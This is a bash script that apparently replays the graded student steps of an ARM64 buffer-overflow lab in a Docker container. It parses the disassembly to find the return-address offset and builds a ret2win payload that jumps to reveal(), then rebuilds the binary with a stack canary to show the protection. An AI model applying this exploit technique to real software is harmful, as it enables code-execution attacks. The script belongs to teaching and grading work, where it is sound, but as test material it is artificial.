#!/bin/bash
# bufoverflow-arm64 graded steps (what a student does, replayed for the native
# proof).  Build the ret2win badfile, run ./stack so the secret reaches
# stack.stdout (code_exec goal), then rebuild stack with the stack protector and
# run it again so the canary reaches stack.stdout (stack_protect goal).  Driven
# through the instrumented interactive login shell so capinout records
# stack.stdout.  Makes no host change (non-PIE: reveal()'s address is fixed).
C=bufoverflow-arm64.bufoverflow.student

# Prepare the ret2win badfile as the lab user (non-interactive; no capture here).
docker exec -i -u ubuntu "$C" bash -c 'cat > /tmp/prep.sh' <<'PREP'
cd ~ && ./compile.sh >/dev/null 2>&1
objdump -d stack > /tmp/stack.dis 2>/dev/null
OFFSET=$(python3 - <<'PY'
import re
dis=open("/tmp/stack.dis").read().splitlines()
F=off=None; inbof=False
for ln in dis:
    if re.search(r"^\s*[0-9a-f]+\s+<bof>:", ln): inbof=True; continue
    if not inbof: continue
    if re.match(r"[0-9a-f]+ <", ln.strip()): break
    m=re.search(r"stp\s+x29,\s*x30,\s*\[sp,\s*#-(0x[0-9a-f]+|\d+)\]!", ln)
    if m and F is None: F=int(m.group(1),0)
    m=re.search(r"sub\s+sp,\s*sp,\s*#(0x[0-9a-f]+|\d+)", ln)
    if m and F is None: F=int(m.group(1),0)
    m=re.search(r"add\s+x0,\s*sp,\s*#(0x[0-9a-f]+|\d+)", ln)
    if m and off is None: off=int(m.group(1),0)
print(F+8-off)
PY
)
RV=$(nm stack | awk '$3=="reveal"{print "0x"$1}')
python3 - "$RV" "$OFFSET" <<'PY'
import sys
addr=int(sys.argv[1],0); off=int(sys.argv[2])
open("badfile","wb").write(bytearray(b"A"*off)+addr.to_bytes(8,"little"))
PY
echo "prep OFFSET=$OFFSET RV=$RV"
PREP
docker exec -u ubuntu "$C" bash /tmp/prep.sh

# Run the vulnerable program through the instrumented interactive login shell so
# capinout captures stack.stdout: first the ret2win run (the secret), then a
# stack-protector build (the canary), then restore the ret2win binary.
( sleep 4; printf 'cd ~\n'; sleep 1
  printf './stack\n'; sleep 3
  printf 'gcc -g -o stack -fstack-protector-all -no-pie stack.c\n'; sleep 3
  printf './stack\n'; sleep 3
  printf './compile.sh\n'; sleep 2
  printf 'exit\n'; sleep 2 ) | script -qfc "docker exec -it $C su - ubuntu" /dev/null | tail -30
echo "STEPS_DONE"
